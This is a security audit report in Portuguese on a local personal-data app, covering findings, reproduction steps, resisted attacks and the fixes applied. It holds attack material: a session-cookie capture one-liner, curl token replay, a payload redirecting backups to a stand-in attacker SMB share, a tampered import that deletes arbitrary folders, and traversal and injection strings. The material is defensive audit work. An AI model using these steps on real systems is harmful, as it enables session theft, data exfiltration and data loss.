# Auditoria de segurança: fase 0 (fundação)

Data: 13/11/2026. Escopo: commit `12f6c5e` (branch `main`), código de `packages/*`, `apps/server`, `apps/web`, `scripts/`, CI e configuração do repositório.

Referências: `SECURITY.md`, `docs/arquitetura.md`, ADRs 0002, 0003 e 0005, OWASP ASVS nível 2 e OWASP Top 10, adaptados a um app local de um usuário.

Método: leitura do código (sem confiar em comentários) e ataque ao servidor real (`node apps/server/src/main.ts`, porta 4411, pasta de dados descartável no scratchpad, front compilado com `npm run build -w @cupula/web`). As requisições hostis foram feitas com sockets crus (controle total de cabeçalhos) e com `fetch`. O disco foi inspecionado com busca binária por marcadores únicos (UTF-8 e UTF-16LE). Os scripts usados ficaram fora do repositório.

## 1. Resumo

| Severidade  | Quantidade |
| ----------- | ---------- |
| Crítico     | 0          |
| Alto        | 0          |
| Médio       | 4          |
| Baixo       | 6          |
| Informativo | 5          |

Veredito: **pode avançar de fase**. A regra é não ter achado Crítico ou Alto aberto, e não há nenhum. As defesas centrais resistiram: Host, Origin e CSRF, criptografia em repouso, sessão, limite de tentativas, arquivos e injeção.

Recomendação: corrigir SEG-0-01 e SEG-0-02 antes de a Cúpula guardar dados reais. Os dois abrem caminho para tirar dados da máquina usando só recursos legítimos do app.

## 2. Tabela de achados

| Id       | Severidade  | Título                                                                                                  | Onde                                                                                                    | Estado                                    |
| -------- | ----------- | ------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------- | ----------------------------------------- |
| SEG-0-01 | Médio       | Cookie de sessão é enviado a qualquer serviço em `127.0.0.1`, de qualquer porta                         | `apps/server/src/session.ts:27`, `apps/server/src/config.ts:8`                                          | provável (comportamento da RFC 6265 §8.5) |
| SEG-0-02 | Médio       | Pasta de backup aceita UNC, `\\?\`, caminho sem unidade e NUL, sem pedir a senha de novo                | `packages/domain/src/services/settings.ts:81`, `packages/contracts/src/settings.ts:24`                  | confirmado por exploração                 |
| SEG-0-03 | Médio       | Exportação adulterada faz a limpeza de backups apagar uma pasta qualquer do disco                       | `packages/domain/src/services/backups.ts:160-164`, `packages/domain/src/vault.ts:429-443`               | confirmado por exploração (teste)         |
| SEG-0-04 | Médio       | Scripts de instalação do npm não estão bloqueados, ao contrário do que diz o `SECURITY.md`              | `.npmrc:1-3`                                                                                            | confirmado                                |
| SEG-0-05 | Baixo       | O bloqueio por inatividade no servidor é anulado pela consulta periódica de notificações                | `packages/domain/src/vault.ts:628-646`, `apps/web/src/api/hooks.ts:203`                                 | confirmado por exploração                 |
| SEG-0-06 | Baixo       | O limite de tentativas é global: qualquer processo local consegue impedir o login do dono               | `packages/domain/src/auth-state.ts:34-88`                                                               | confirmado por exploração                 |
| SEG-0-07 | Baixo       | Não existe gitleaks antes do commit (prometido) e as ações do CI estão fixadas por tag, não por SHA     | `SECURITY.md` (Segredos), `.github/workflows/ci.yml:15,18,37`                                           | confirmado                                |
| SEG-0-08 | Baixo       | Excluir nunca apaga: o conteúdo continua no banco, no histórico, nos blobs, nos backups e na exportação | `packages/domain/src/services/files.ts:151-163`, `packages/domain/src/core.ts:84-106`, `exporter.ts:61` | endurecimento                             |
| SEG-0-09 | Baixo       | Falhas de autenticação não deixam registro (ASVS V7)                                                    | `packages/domain/src/vault.ts:237-252`                                                                  | endurecimento                             |
| SEG-0-10 | Baixo       | A exportação em claro e a troca da pasta de backup não pedem a senha de novo                            | `apps/server/src/routes/system.ts:71`, `apps/server/src/routes/core.ts:262`                             | endurecimento                             |
| SEG-0-11 | Informativo | Trocar a senha não protege os backups antigos                                                           | `packages/domain/src/backup-folder.ts:101`, `vault.ts:736`                                              | observação                                |
| SEG-0-12 | Informativo | Vulnerabilidades moderadas em dependências de desenvolvimento                                           | `package-lock.json` (esbuild via drizzle-kit, minimatch via eslint)                                     | observação                                |
| SEG-0-13 | Informativo | Campo multipart `__proto__` é aceito em silêncio; `originalName` guarda caracteres de formatação (RTL)  | `apps/server/src/routes/files.ts:114-119`, `packages/domain/src/services/files.ts:37-41`                | observação                                |
| SEG-0-14 | Informativo | O proxy de desenvolvimento do Vite reescreve `Origin` (só em dev)                                       | `apps/web/vite.config.ts:15-28`                                                                         | observação                                |
| SEG-0-15 | Informativo | Metadados visíveis no disco: manifesto em claro, tamanho dos blobs, ACL herdada na exportação           | `backup-folder.ts:115-123`, `exporter.ts:44`                                                            | observação                                |

## 3. Achados

### SEG-0-01 (Médio): cookie de sessão é enviado a qualquer serviço em `127.0.0.1`, de qualquer porta

**Descrição.** O cookie `cupula_session` é host-only para `127.0.0.1`, sem `Domain`. Cookies não são isolados por porta (RFC 6265 §8.5: "cookies do not provide isolation by port"). Assim, o navegador manda o token da Cúpula para **qualquer** servidor HTTP em `127.0.0.1:<outra porta>` que a pessoa abrir: outro app local, o servidor de desenvolvimento de um repositório não confiável, um contêiner com porta mapeada, um serviço de outro usuário do sistema. `SameSite=Strict` não ajuda: abrir `http://127.0.0.1:3000` direto na barra de endereço é navegação same-site, e o cookie vai junto. O servidor que recebe o token o reaproveita a partir de um processo comum. Fora do navegador, `Origin`, `X-Cupula-Request` e `Sec-Fetch-Site` são cabeçalhos que ele mesmo escreve.

**Como reproduzir.** Não foi reproduzido em navegador nesta auditoria. É o comportamento especificado e implementado por Chrome, Firefox e Safari. Roteiro:

1. Entre na Cúpula em `http://127.0.0.1:4317`.
2. Rode `node -e "require('http').createServer((q,s)=>{console.log(q.headers.cookie);s.end('ok')}).listen(3000,'127.0.0.1')"` e abra `http://127.0.0.1:3000` no mesmo navegador. O terminal imprime `cupula_session=<token>`.
3. Com esse token, `curl -H "Host: 127.0.0.1:4317" -H "Cookie: cupula_session=<token>" http://127.0.0.1:4317/api/v1/reminders` devolve os dados. Para alterar: `-X POST -H "Origin: http://127.0.0.1:4317" -H "X-Cupula-Request: 1"`.

A reutilização do token por um processo comum foi confirmada: todos os testes autenticados desta auditoria usaram um token copiado para um script.

**Impacto no modelo.** Adversário "outro programa neste computador". Aqui ele não precisa da memória do processo nem dos cookies do navegador: basta que a pessoa visite uma porta local. Enquanto a sessão estiver desbloqueada, ele lê tudo e pode chamar `POST /export`, trocar a pasta de backup (SEG-0-02) e desfazer ações. O bloqueio por inatividade limita a janela, mas veja SEG-0-05.

**Correção recomendada.**

1. Servir a Cúpula em um nome próprio, por exemplo `http://cupula.localhost:<porta>`. Chrome, Edge e Firefox resolvem `*.localhost` para o loopback sem DNS. Pôr esse nome na lista fechada de `Host`/`Origin` e redirecionar `127.0.0.1` e `localhost` para ele. Assim o cookie só volta para `cupula.localhost`.
2. Marcar o cookie como `Secure` quando o host for `localhost` ou `*.localhost`. Os navegadores tratam esses hosts como contexto seguro mesmo em http, e isso bloqueia a leitura do cookie por páginas http de outros hosts.
3. Documentar no `SECURITY.md` que um serviço local visitado pela pessoa é um vetor.

### SEG-0-02 (Médio): pasta de backup aceita UNC, `\\?\`, caminho sem unidade e NUL, sem pedir a senha de novo

**Descrição.** `PATCH /settings` aceita em `backup.dir` qualquer texto de até 1024 caracteres para o qual `path.isAbsolute` diga sim. No Windows isso inclui `\\host\share` (UNC), `\\?\C:\...`, `\pasta` (raiz da unidade atual) e texto com NUL. O schema não barra caracteres de controle. O backup diário grava ali `cupula.db` (cifrado), `keystore.json` e todos os blobs. A alteração só exige uma sessão, não a senha.

**Como reproduzir** (servidor real, sessão válida):

```
PATCH /api/v1/settings  {"backup":{"dir":"\\\\atacante.example\\share"}}   -> 200, gravado
PATCH /api/v1/settings  {"backup":{"dir":"\\\\?\\C:\\Windows\\Temp"}}       -> 200
PATCH /api/v1/settings  {"backup":{"dir":"C:\\a\u0000b"}}                   -> 200; POST /backups depois -> 500
PATCH /api/v1/settings  {"backup":{"dir":"\\semdrive"}}                      -> 200
POST  /api/v1/backups   (com dir = \\host-inexistente-seg.invalid\share)     -> 500; log: "Error (UNKNOWN)" (tentou a rede)
```

Um caminho com uma barra só (`\localhost\C$\...`) foi aceito e o backup completo foi gravado em `C:\localhost\...`, criando pastas na raiz da unidade. Teste que reproduz: `packages/domain/src/backup.security.test.ts`, bloco `SEG-0-02` (dois `it.fails`).

**Impacto no modelo.** Quem tiver uma sessão (SEG-0-01, XSS futuro quando entrar conteúdo rico, ou um agente de IA ou MCP com acesso às configurações, previsto no `SECURITY.md`) redireciona os backups para uma máquina sua. Leva o banco cifrado e o `keystore.json` para atacar a senha offline (Argon2id caro, mas sem limite de tentativas). De brinde, o Windows envia o hash NetNTLMv2 da conta ao abrir o compartilhamento SMB. Com NUL, o backup diário passa a falhar sempre e em silêncio, o que leva à perda de dados se o disco falhar.

**Correção recomendada.**

- Em `settingsService.patch` (e no schema), aceitar só caminho local com letra de unidade (`/^[A-Za-z]:\\/`). Recusar prefixo `\\` (UNC e `\\?\`), caminho sem unidade, caractere de controle, `..` e qualquer pasta dentro de `dataDir/files`.
- Conferir no momento do PATCH que a pasta existe ou pode ser criada, e que um arquivo de teste pode ser escrito nela.
- Exigir a senha mestra (reautenticação) para mudar `backup.dir` e registrar a mudança com destaque no histórico.
- Se backup em rede for desejado no futuro, entrar por opção explícita e documentada em ADR.

### SEG-0-03 (Médio): exportação adulterada faz a limpeza de backups apagar uma pasta qualquer do disco

**Descrição.** `npm run import` carrega no banco **todas** as tabelas do `data.json`, menos `sessions`, inclusive `backups`. A limpeza diária (`prune`) apaga com `rm -rf` o `path` gravado nas linhas `auto` que passam do limite, desde que exista um `manifest.json` nessa pasta. Esse arquivo é comum em projetos web. O caminho vem do arquivo importado e não é conferido contra a raiz de backups. O mesmo `data.json` também pode trazer `settings.backup.dir` apontando para UNC (SEG-0-02) e linhas em `jobs` e `activity_log` arbitrárias.

**Como reproduzir.** `npx vitest run packages/domain/src/backup.security.test.ts`, teste "a limpeza (prune) não apaga pasta fora da raiz de backups...". Ele faz uma exportação legítima, injeta 15 linhas `auto` em `tables.backups`, com a mais antiga apontando para uma pasta da vítima que tem `manifest.json` e `importante.txt`, importa com `importExport`, faz login e chama `backups.prune`. Resultado observado sem o `.fails`: `AssertionError: expected false to be true`. A pasta da vítima foi apagada.

**Impacto no modelo.** Exige que a pessoa importe uma exportação adulterada. Isso é pouco provável: quem altera a pasta de exportação já tem acesso ao disco. Mas o dano é perda de dados **fora** da Cúpula, acionada por uma tarefa automática dias depois.

**Correção recomendada.**

- No `prune`, apagar só pastas cujo caminho real (`realpath`) esteja dentro da raiz de backups atual ou da padrão, cujo nome bata com o carimbo (`^\d{8}-\d{6}(-\d+)?$`) e cujo `manifest.json` passe por `checkBackupFolder`.
- Na importação, não carregar `backups`, `jobs` nem `settings.backup.dir`. São estado da máquina de origem, não dados da pessoa. Pôr essas tabelas em `EXPORT_EXCLUDED_TABLES` na importação, ou validar linha a linha com os schemas de `contracts`.

### SEG-0-04 (Médio): scripts de instalação do npm não estão bloqueados

**Descrição.** O `SECURITY.md` lista na defesa da cadeia de suprimentos "scripts de instalação bloqueados por padrão". O `.npmrc` tem só `save-exact`, `engine-strict` e `fund`. Não tem `ignore-scripts=true`. O `package-lock.json` tem 4 pacotes com `hasInstallScript` (esbuild em três versões e fsevents), que rodam em `npm ci`, inclusive no CI.

**Como reproduzir.** `cat .npmrc` e `grep -c hasInstallScript package-lock.json` (resultado: 4).

**Impacto no modelo.** Adversário "dependência comprometida". O `postinstall` é o vetor mais usado nos ataques reais de npm e roda antes de qualquer revisão, na máquina e no CI.

**Correção recomendada.** Pôr `ignore-scripts=true` no `.npmrc`. Os binários nativos de produção (`better-sqlite3-multiple-ciphers`, `@node-rs/argon2`) vêm por pacotes pré-compilados. O esbuild funciona sem o `postinstall` desde que o pacote da plataforma esteja instalado. Se algum pacote precisar de script, rodar `npm rebuild <pacote>` explicitamente, documentado. Adicionar ao CI uma checagem de que o `.npmrc` continua assim.

### SEG-0-05 (Baixo): o bloqueio por inatividade no servidor é anulado pela consulta periódica

**Descrição.** `Vault.authenticate` atualiza `lastSeen` em toda requisição autenticada, inclusive no `GET /status` público. O front consulta `/notifications` a cada 60 s (`refetchInterval`). Com a aba visível, o servidor nunca bloqueia sozinho. O componente `IdleLock` do front compensa isso pedindo `POST /auth/lock`. A defesa prometida ("bloqueio por inatividade") passa então a depender do JavaScript do cliente.

**Como reproduzir.** Com `autoLockMinutes = 1`, um script consultou `/api/v1/notifications` a cada 40 s durante 150 s. Depois disso, `GET /auth/session` → `{"locked":false}` e `GET /reminders` devolveu os dados. Depois de 70 s sem requisição nenhuma → `{"locked":true}`.

**Impacto no modelo.** Pequeno enquanto o `IdleLock` funcionar. Mas qualquer cliente que fique consultando (outra aba, extensão, um futuro cliente MCP, um token roubado por SEG-0-01) mantém a sessão aberta para sempre.

**Correção recomendada.** Não contar requisições de fundo como atividade. Por exemplo, um cabeçalho `X-Cupula-Background: 1` nas consultas periódicas, que faz `authenticate` validar sem atualizar `lastSeen`. Também não atualizar `lastSeen` no `GET /status`. Assim o servidor volta a ser a autoridade.

### SEG-0-06 (Baixo): o limite de tentativas é global

**Descrição.** O contador de `auth-state.json` é único. Login, unlock e troca de senha somam no mesmo lugar, o que está certo contra adivinhação. Mas qualquer processo local, sem sessão, consegue manter o dono fora: 5 `POST /auth/login` errados geram 30 s de espera, depois 60 s, e assim até 15 min, renovável indefinidamente.

**Como reproduzir.** Três falhas (login, unlock, change-password) seguidas de 6 logins errados em paralelo: as respostas foram `401, 401, 429, 429, 429, 429`, e `auth-state.json` ficou com `{"failures":5,"lockedUntil":...}`. Logo depois, a senha **certa** recebeu `429`.

**Impacto no modelo.** Negação de serviço pelo adversário "outro programa neste computador". Não expõe dados. Apagar `auth-state.json` zera o contador, mas isso exige acesso ao disco, e aí a adivinhação offline já seria possível. É risco aceito e merece uma linha no `SECURITY.md`.

**Correção recomendada.** Documentar o comportamento. Opcionalmente, deixar uma tentativa fora da contagem para quem já tem cookie de sessão válido (unlock), ou mostrar na tela o motivo e o tempo da espera para a pessoa perceber o ataque.

### SEG-0-07 (Baixo): sem gitleaks antes do commit; ações do CI fixadas por tag

**Descrição.** O `SECURITY.md` promete "varredura de segredos (gitleaks) no CI e antes de cada commit". Não existe hook (`.git/hooks` só tem amostras, nenhum `core.hooksPath`) e `gitleaks` não está instalado na máquina. No CI, `actions/checkout@v4`, `actions/setup-node@v4` e `gitleaks/gitleaks-action@v2` estão fixadas por tag móvel. O passo `npm audit` cobre só produção (`--omit=dev`).

**Correção recomendada.** Fixar as ações por SHA de commit, com comentário da versão. Adicionar um hook versionado (por exemplo `.githooks/pre-commit` com `git config core.hooksPath .githooks` no `npm install` ou documentado) que rode `gitleaks protect --staged`. Ou então ajustar o `SECURITY.md` para dizer só "no CI".

### SEG-0-08 (Baixo): excluir nunca apaga

**Descrição.** Toda exclusão é lógica (`deleted_at`). O conteúdo continua no banco, inteiro no `before_json`/`after_json` de `activity_log`, nos blobs (que nunca são removidos), em todos os backups e na exportação, que inclui "inclusive os excluídos". Para diário e dados de outras pessoas, a pessoa não tem como de fato apagar algo.

**Correção recomendada.** Planejar uma "exclusão definitiva" (purga): apagar a linha, os retratos no histórico e o blob, e avisar que backups antigos ainda guardam o dado até saírem da rotação. Não exportar linhas excluídas por padrão.

### SEG-0-09 (Baixo): falhas de autenticação não deixam registro

**Descrição.** Senha errada no login, unlock ou troca não gera linha no log do servidor nem no histórico. Só o contador de `auth-state.json` muda. Ataques como o de SEG-0-06 passam sem rastro (ASVS V7.1/V7.2).

**Correção recomendada.** Registrar no log do servidor um evento `auth.failed` (rota, contador, sem senha), e no histórico depois do próximo login bem-sucedido ("N tentativas falhas desde o último acesso").

### SEG-0-10 (Baixo): ações sensíveis sem reautenticação

**Descrição.** `POST /export` grava **tudo em claro** no disco, e `PATCH /settings` muda o destino dos backups (SEG-0-02). As duas operações só exigem uma sessão desbloqueada. ASVS V4.3 e V3 recomendam confirmar a senha nas operações de alto impacto.

**Correção recomendada.** Exigir `password` no corpo dessas duas rotas, conferida pelo mesmo `#verifyPassword` (sujeito ao limite de tentativas).

### SEG-0-11 (Informativo): trocar a senha não protege os backups antigos

Cada backup leva uma cópia do `keystore.json` da época, e a chave mestra não muda com a troca de senha. Se a senha antiga vazou, os backups existentes continuam abríveis com ela. O ADR 0005 fala disso só como requisito de restauração. Sugestão: avisar na tela de troca de senha. Ou oferecer "reembrulhar os backups", que regrava `keystore.json` em cada pasta e atualiza o manifesto.

### SEG-0-12 (Informativo): vulnerabilidades moderadas em dependências de desenvolvimento

`npm audit --omit=dev`: 0 vulnerabilidades. `npm audit` completo: 13 moderadas, todas de desenvolvimento. São elas: `esbuild` antigo dentro de `drizzle-kit`/`@esbuild-kit` (GHSA-67mh-4wv8-2f99, servidor de desenvolvimento do esbuild, que o projeto não usa) e `minimatch` dentro do `eslint`/`typescript-eslint` (GHSA-g3hv-75wg-m249, ReDoS). Acompanhar as atualizações. Não bloqueia.

### SEG-0-13 (Informativo): validação do multipart e nome original

- Um campo de texto `__proto__` no upload é aceito em silêncio. `fields['__proto__'] = 'x'` não cria chave, e o `strictObject` não vê o campo. Com valor arquivo, troca o protótipo do objeto local e dá 400. Não há poluição global. Sugestão: montar `fields` com `Object.create(null)` ou `Object.fromEntries`.
- `storedName` remove só `\p{Cc}`. `originalName` guarda U+202E e outros `\p{Cf}`, e volta na API. O `safeName` e o `Content-Disposition` estão corretos. Quando a interface mostrar nomes de arquivo, usar o `safeName` ou isolar com `<bdi>`.

### SEG-0-14 (Informativo): proxy do Vite reescreve `Origin`

Em desenvolvimento, o proxy troca `Origin` pela origem do servidor em **qualquer** requisição. A conferência de `Origin` deixa de valer para o que passa por `127.0.0.1:5173`. O que segura é o `Sec-Fetch-Site: cross-site`/`same-site`, repassado pelo proxy e recusado pelo servidor, mais o `allowedHosts` do Vite 8. Não afeta produção (o servidor serve o `dist` direto). Sugestão: no `proxyReq`, recusar quando `sec-fetch-site` não for `same-origin` em vez de só reescrever.

### SEG-0-15 (Informativo): metadados visíveis no disco

O `manifest.json` dos backups fica em claro e lista os ids, a quantidade e o tamanho de cada anexo. O tamanho de cada blob é o do arquivo mais 29 bytes. A pasta `exports/` é criada com a ACL herdada da pasta de dados, sem restrição própria. Aceitável no modelo. Registrar em `SECURITY.md`.

## 4. O que foi atacado e resistiu

Rede e HTTP (servidor real):

- Escuta: `Get-NetTCPConnection` mostrou só `127.0.0.1:4411`, sem opção de ambiente para outro endereço.
- `Host`: `evil.com`, `evil.com:4411`, `127.0.0.1` sem porta, `localhost.:4411`, `[::1]:4411`, `127.0.0.1:04411`, `0x7f000001:4411`, userinfo (`a@...`, 400 do parser), Host duplicado nas duas ordens e HTTP/1.0 sem Host deram todos 403. `LOCALHOST:4411` deu 200, o que está correto (comparação sem diferenciar maiúsculas). A forma absoluta na linha de requisição (`GET http://evil.com/...` com `Host` válido) foi atendida, mas quem decide é o `Host`. Com `Host` hostil e URL válida: 403.
- `Origin`: `http://evil.com`, `null`, com barra final, em maiúsculas e duplicado deram 403.
- `Sec-Fetch-Site: cross-site` deu 403 em tudo. `same-site` deu 403 na API e foi permitido nos estáticos, como esperado.
- `OPTIONS` (preflight, de qualquer origem) deu 403, sem nenhum cabeçalho `Access-Control-*`.
- CSRF em `POST /auth/setup` (rota pública): `text/plain`, formulário, sem `X-Cupula-Request`, `X-Cupula-Request: true`, sem `Origin` e com `Origin` hostil deram 403. `text/plain` ou sem `Content-Type` com cabeçalho e origem válidos deram 415. `X-HTTP-Method-Override` foi ignorado.
- Corpo: 2 MiB com `Content-Length` foi recusado antes da leitura. 3 MiB em `chunked` deu 413.
- Caminhos: `//api/v1/settings` e `/API/v1/settings` caem no front (index.html, sem dados). `/%61pi/...`, `/api/v1/%73ettings`, barra final, `/./`, `/x/../` e `;x` deram 401, porque a sessão e a rota usam o mesmo caminho decodificado. `HEAD` sem sessão deu 401.
- Estáticos: `../`, `%2e%2e`, `%2e%2e%2f`, `..%5c`, NUL, `C:/Windows/win.ini` deram 404. `index.html::$DATA` e `INDEX~1.HTM` serviram o próprio `index.html`, sem sair da pasta.
- Cabeçalhos em toda resposta, inclusive nas recusas: CSP do contrato, `nosniff`, `no-referrer`, COOP, CORP, `Permissions-Policy`, `X-Frame-Options: DENY` e `Cache-Control: no-store` na API.

Autenticação e sessão:

- Dois setups simultâneos: um deu 200 e o outro 409 (`invalid_state`). Só um `Set-Cookie`.
- Cookie: `HttpOnly; SameSite=Strict; Path=/; Max-Age=604799`, token de 32 bytes aleatórios. O banco guarda só o SHA-256.
- Limite de tentativas: soma login, unlock e troca de senha. Seis tentativas em paralelo são serializadas pela fila e as excedentes recebem 429 sem pagar o KDF. Persiste em arquivo e sobrevive ao reinício. A mensagem de falha é única, e o tempo é o mesmo com senha errada (cerca de 0,5 s, KDF sempre roda).
- Fixação de sessão: cookie forjado mandado no login é ignorado, e o token novo é do servidor. O forjado dá 401.
- Logout invalida o token (401 depois). Token com mais de 128 caracteres dá 401. Dois cookies com o mesmo nome, o primeiro inválido, dão 401.
- Reinício: estado `sealed`. O token anterior dá 401 antes e depois do novo login (todas as sessões são encerradas ao abrir).
- Sessão bloqueada: só `status`, `auth/session`, `unlock` e `logout` atendem. `settings`, `openapi.json`, `files/:id`, `change-password`, `export` e `lock` dão 423.
- Rotas sem sessão: só `status`, `setup` e `login`. `openapi.json` exige sessão.

Criptografia e disco (busca por marcadores em `cupula.db`, `-wal`, `-shm`, `files/`, `backups/`):

- `cupula.db`, `cupula.db-wal` e a cópia `VACUUM INTO` do backup não têm nenhum marcador nem o texto `SQLite format 3`, e a entropia é cerca de 7,95 bits/byte. O `-shm` não tem conteúdo. Os blobs estão cifrados (AES-256-GCM, IV aleatório, AAD = id). Só a exportação tem texto em claro, como esperado.
- Argon2id v1.3, 256 MiB, t=3, p=1, sal de 16 bytes, senha em NFKC. O AAD do embrulho inclui versão, parâmetros e sal, e os parâmetros abaixo do mínimo ou acima do teto são recusados (rebaixamento e DoS por `keystore.json`). HKDF com `info` separado. A chave do SQLCipher passa em hexadecimal validado por regex. O erro `SQLITE_NOTADB` é trocado por um erro sem `cause`. As chaves são zeradas ao fechar. Não há `Math.random` em código de segurança: tokens, ids, IV e sal vêm de `crypto`.
- Logs do servidor: só método, rota (padrão), status, duração e id. Nenhum marcador, caminho de usuário, cookie ou texto de busca. Erros internos saem como `Erro interno: <Nome> (<CÓDIGO>)`.

Entrada e saída:

- Todas as rotas têm schema Zod `strictObject`. Campos extras, `__proto__` e `constructor` no JSON dão 400. Mensagens de validação não repetem o valor enviado.
- FTS5: `"`, `a" OR "b`, `NEAR(`, `title:`, `*`, `^`, `'; DROP TABLE`, NUL: nenhum erro e nenhuma mudança de estrutura (cada termo vira frase entre aspas). `entityTypes` com SQL deu 400. Limites de `q`, `limit` e paginação são respeitados.
- SQL: nenhuma concatenação com entrada. Identificadores dinâmicos só depois de baterem com o schema real (`export.ts`). `VACUUM INTO ?` usa parâmetro vinculado.
- Cursor forjado ou malformado deu 400. Id em maiúsculas ou fora do padrão deu 400.
- `entity_type` desconhecido ou não vinculável (`users`, `session`, `notification`, `link`) deu 400. Todos os serviços filtram por `user_id` em leitura, escrita e desfazer.

Arquivos:

- HTML e SVG viram `attachment`. SVG com prólogo XML vira `application/xml` e `attachment`. Poliglotas GIF+HTML e PDF+HTML ficam com o tipo da assinatura, `nosniff` e `CSP: sandbox; default-src 'none'`. HTML depois de 64 KiB e XHTML com namespace viram `text/plain` com `nosniff` (não executa). HTML em UTF-16 e WebM falso viram `octet-stream` e `attachment`. Arquivo vazio dá 400. Dois arquivos dão 400. Campo extra dá 400.
- `Content-Disposition`: aspas, `;`, CRLF, RTL e nomes reservados (`CON` vira `_CON.txt`) são saneados. `filename*` usa RFC 5987 correto. Não há injeção de cabeçalho.
- Armazenamento: só aceita UUID em minúsculas e confere o caminho final. `link()` atômico evita sobrescrita.

Front (`dist`):

- `index.html` sem script ou estilo inline. Nenhum `eval`/`new Function` no bundle (Zod em `jitless`). `dangerouslySetInnerHTML` e `innerHTML` aparecem só dentro do React. Não há `href` montado com dado da API, nem service worker. `localStorage` guarda só tema e densidade. `sessionStorage` guarda só a posição de rolagem do react-router. A senha não vai para armazenamento, URL nem log (há teste para isso).

Cadeia de suprimentos:

- `npm audit --omit=dev`: 0. Licenças (`node scripts/check-licenses.mjs`): ok. Versões fixas. CI com `permissions: contents: read`.
- Histórico do git (9 commits, `git log -p --all`): nenhum segredo real. Só senhas de teste. Nenhum `.env`, `.pem`, `keystore.json` ou `.db` versionado. `gitleaks` não está instalado na máquina, então a varredura foi feita por expressões regulares.

## 5. O que não foi auditado ou não deu para testar

- **Navegador real**: SEG-0-01, CSP efetiva, `Sec-Fetch-*` reais e o comportamento do visualizador de PDF com `sandbox` não foram exercitados em navegador. As conclusões vêm da especificação e dos cabeçalhos.
- **SMB real**: não foi montado um compartilhamento externo. O envio do backup e do hash NTLM em SEG-0-02 vem do comportamento documentado do Windows e da tentativa de rede registrada no log (`Error (UNKNOWN)`).
- **Restauração (`npm run restore`) e importação pela linha de comando** só foram analisadas no código e pelo teste de domínio. Os scripts exigem terminal interativo.
- **Memória do processo**: zeragem e cópias das chaves em strings JS (a senha e o hexadecimal da chave do banco são strings imutáveis) não foram medidas. É risco aceito no `SECURITY.md`.
- **Agendador sob carga**, corrida entre backup e escrita e consumo de memória no upload de 50 MiB em paralelo (cerca de 3 cópias por envio) não foram testados.
- **Integridade do SQLCipher** (HMAC por página) contra adulteração do arquivo não foi testada à parte.
- **Agente de IA, MCP, integrações Google**: ainda não existem na fase 0.
- **Observação do teste**: ao passar um caminho UNC pelo Git Bash, as barras foram reduzidas e o servidor aceitou `\localhost\...` e `\127.0.0.1\...`. Com isso foram criadas as pastas `C:\localhost` e `C:\127.0.0.1` com cópias de backup **cifradas** do cofre de teste, já apagado. Elas precisam ser removidas à mão: a remoção pela ferramenta foi bloqueada por ser na raiz do sistema. Isso também demonstra SEG-0-02.

## Testes que reproduzem os achados

- `packages/domain/src/backup.security.test.ts`: SEG-0-02 (UNC e NUL aceitos) e SEG-0-03 (prune apaga pasta arbitrária depois de importação adulterada). Os três estão marcados com `it.fails`. Quem corrigir remove a marca. Conferido que, sem a marca, os três falham pela asserção de segurança, e não por erro de montagem.

## Correções aplicadas

Data: 13/11/2026. Feitas pelo agente de backend/frontend conforme as decisões do arquiteto. A parte acima é do auditor e não foi alterada. Critérios de pronto, na raiz: `npm run typecheck`, `npx eslint .`, `npx prettier --check .`, `npx vitest run` (36 arquivos, 698 testes, nenhum `it.fails`) e `npm run build -w @cupula/web`, todos verdes.

Verificação real no Chrome (headless, `puppeteer-core`, Chrome instalado), servidor real com `CUPULA_PORT=4421` e dados descartáveis no scratchpad, front compilado.

### SEG-0-01: cookie isolado pelo nome canônico `cupula.localhost`

- O que mudou: `apps/server/src/config.ts` (`CANONICAL_HOSTNAME`, `canonicalHost`, `canonicalOrigin`); `security.ts`: `hostAllowlist` só atende `cupula.localhost:<porta>`; GET/HEAD fora de `/api` em `127.0.0.1`/`localhost` recebe `308` montado com valores do servidor; o resto, `403`. `originCheck` só aceita `http://cupula.localhost:<porta>`. `session.ts`: cookie `__Host-cupula_session` com `HttpOnly; Secure; SameSite=Strict; Path=/`, sem `Domain`. O servidor continua escutando só em `127.0.0.1`. `main.ts` e `scripts/dev.mjs` mostram a URL canônica; `vite.config.ts` reescreve `Host` para o nome canônico e só troca o `Origin` do próprio front (fecha também SEG-0-14).
- Regra de `Sec-Fetch-Site`: na `/api`, só `same-origin`, `none` ou ausente. Fora da `/api`, o mesmo, salvo navegação de documento (GET/HEAD com `Sec-Fetch-Mode: navigate` e `Sec-Fetch-Dest: document`), que passa com qualquer valor: só recebe o front, não leva cookie `Strict` e não pode ir para moldura. `same-site` deixou de passar nos estáticos.
- Verificado no Chrome: `http://127.0.0.1:4421/configuracoes` respondeu `308` para `http://cupula.localhost:4421/configuracoes` (a navegação digitada chegou com `Sec-Fetch-Site: none`); vindo de um link em outra porta, as duas etapas chegaram como `cross-site`, sem cookie, e a página abriu (200). `window.isSecureContext` é verdadeiro em `cupula.localhost`; o Chrome guardou `__Host-cupula_session` (domínio `cupula.localhost`, `secure`, `httpOnly`, `Strict`) e o mandou em todas as chamadas da API depois do setup e depois de recarregar (sessão mantida). Um servidor em `127.0.0.1:4422` e em `localhost:4422` recebeu `cookie: null` em todas as requisições; a página dele tentou 4 chamadas à API (CORS, `no-cors`, pelo nome antigo e `POST /export`): todas `Failed to fetch` no navegador e `403` no servidor. Vite em desenvolvimento conferido no Chrome: setup, recarregar e cookie em `cupula.localhost` pelo proxy.
- Testes: `apps/server/src/security.test.ts` (Host, `308`, destino do redirecionamento com `//evil.com`, Origin, `Sec-Fetch-*`, atributos do cookie).

### SEG-0-02 e SEG-0-10: pasta de backup e ações sensíveis

- O que mudou: `packages/domain/src/backup-dir.ts` (`validateBackupDir`, função pura para Windows e POSIX); `services/settings.ts` valida, recusa pasta dentro de `files/`, devolve a pasta normalizada e recusa a troca sem reautenticação (`ForbiddenError`); valor gravado inválido volta à pasta padrão na leitura. `vault.ts`: `confirmPassword`, `updateSettings` (valida antes de conferir a senha, para entrada inválida não gastar tentativa) e `exportPlain`. Contratos: `backup.dir` sem caracteres de controle, `password` opcional no `PATCH /settings` e obrigatória no `POST /export`. Rotas usam os métodos do cofre. Telas: `confirm-password.tsx` (diálogo com a senha; o estado é desmontado ao fechar) usado na troca da pasta e na exportação; senha errada fica no diálogo e não derruba a sessão.
- Verificado no Chrome: UNC recusado com a mensagem no campo; senha errada no diálogo mostrou "A senha não confere." e nada mudou; senha certa gravou a pasta e o backup manual saiu nela; exportação pediu a senha e concluiu; nada da senha em `localStorage`/`sessionStorage`; sair e entrar de novo funcionaram. Log: uma linha `auth.failed` com `action: reauth`.
